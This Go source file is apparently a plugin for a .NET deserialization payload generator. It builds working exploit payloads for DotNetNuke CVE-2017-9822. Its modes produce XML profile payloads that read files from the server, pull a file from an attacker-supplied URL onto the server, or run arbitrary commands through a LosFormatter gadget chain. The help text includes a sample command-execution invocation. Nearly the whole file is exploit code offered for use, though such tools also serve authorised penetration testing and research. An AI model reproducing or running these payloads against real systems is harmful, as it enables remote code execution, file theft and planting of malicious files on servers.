package plugin

import (
	"flag"
	"fmt"
	"io"

	"g0serial/internal/escape"
	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func init() { Register(&DotNetNuke{}) }

// dotnetnuke
type DotNetNuke struct{}

func (*DotNetNuke) Name() string { return "DotNetNuke" }

func (*DotNetNuke) Description() string { return "Generates payload for DotNetNuke CVE-2017-9822" }

func (*DotNetNuke) Help() string {
	return `Plugin: DotNetNuke - Generates payload for DotNetNuke CVE-2017-9822

Options:
  -m, --mode=MODE      read_file | write_file | run_command
  -c, --command=CMD    command to run in run_command mode
  -u, --url=URL        URL to fetch from in write_file mode
  -f, --file=PATH      file to read or write
      --minify         minify the payload

Example:
  g0serial -p DotNetNuke -m run_command -c "cmd /c calc"
`
}

func (p *DotNetNuke) Build(args []string, opts spec.Options) ([]byte, error) {
	var mode, command, url, path string
	fs := flag.NewFlagSet("DotNetNuke", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.StringVar(&mode, "m", "", "mode")
	fs.StringVar(&mode, "mode", "", "mode")
	fs.StringVar(&command, "c", "", "command")
	fs.StringVar(&command, "command", "", "command")
	fs.StringVar(&url, "u", "", "url")
	fs.StringVar(&url, "url", "", "url")
	fs.StringVar(&path, "f", "", "file")
	fs.StringVar(&path, "file", "", "file")
	if err := fs.Parse(args); err != nil {
		return nil, err
	}

	var payload string
	switch mode {
	case "write_file":
		if path == "" || url == "" {
			return nil, fmt.Errorf("write_file needs --file and --url")
		}
		payload = `<profile><item key="name1: key1" type="System.Data.Services.Internal.ExpandedWrapper` +
			"`2" + `[[DotNetNuke.Common.Utilities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"><ExpandedWrapperOfFileSystemUtilsObjectDataProvider xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><ExpandedElement/><ProjectedProperty0><MethodName>PullFile</MethodName><MethodParameters><anyType xsi:type="xsd:string">` +
			escape.XMLText(url) + `</anyType><anyType xsi:type="xsd:string">` + escape.XMLText(path) + `</anyType></MethodParameters><ObjectInstance xsi:type="FileSystemUtils"></ObjectInstance></ProjectedProperty0></ExpandedWrapperOfFileSystemUtilsObjectDataProvider></item></profile>`

	case "read_file":
		if path == "" {
			return nil, fmt.Errorf("read_file needs --file")
		}
		payload = `<profile><item key="name1: key1" type="System.Data.Services.Internal.ExpandedWrapper` +
			"`2" + `[[DotNetNuke.Common.Utilities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"><ExpandedWrapperOfFileSystemUtilsObjectDataProvider xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><ExpandedElement/><ProjectedProperty0><MethodName>WriteFile</MethodName><MethodParameters><anyType xsi:type="xsd:string">` +
			escape.XMLText(path) + `</anyType></MethodParameters><ObjectInstance xsi:type="FileSystemUtils"></ObjectInstance></ProjectedProperty0></ExpandedWrapperOfFileSystemUtilsObjectDataProvider></item></profile>`

	case "run_command":
		if command == "" {
			return nil, fmt.Errorf("run_command needs --command")
		}
		los, err := losPayload(command, opts)
		if err != nil {
			return nil, err
		}
		payload = `<profile><item key="key" type="System.Data.Services.Internal.ExpandedWrapper` +
			"`2" + `[[System.Web.UI.ObjectStateFormatter, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"><ExpandedWrapperOfObjectStateFormatterObjectDataProvider><ProjectedProperty0><ObjectInstance p3:type="ObjectStateFormatter" xmlns:p3="http://www.w3.org/2001/XMLSchema-instance" /><MethodName>Deserialize</MethodName><MethodParameters><anyType xmlns:q1="http://www.w3.org/2001/XMLSchema" p5:type="q1:string" xmlns:p5="http://www.w3.org/2001/XMLSchema-instance">` +
			string(los) + `</anyType></MethodParameters></ProjectedProperty0></ExpandedWrapperOfObjectStateFormatterObjectDataProvider></item></profile>`

	default:
		return nil, fmt.Errorf("invalid mode %q (use read_file, write_file or run_command)", mode)
	}

	if opts.Minify {
		payload = escape.MinifyXML(payload)
	}
	return []byte(payload), nil
}

// los de tfrp
func losPayload(command string, opts spec.Options) ([]byte, error) {
	g, err := gadget.MustGet("TextFormattingRunProperties")
	if err != nil {
		return nil, err
	}
	node, err := g.Build(spec.FormatterLosFormatter, spec.SplitCommand(command, false), opts)
	if err != nil {
		return nil, err
	}
	f, err := formatter.MustGet("LosFormatter")
	if err != nil {
		return nil, err
	}
	return f.Serialize(node, opts)
}
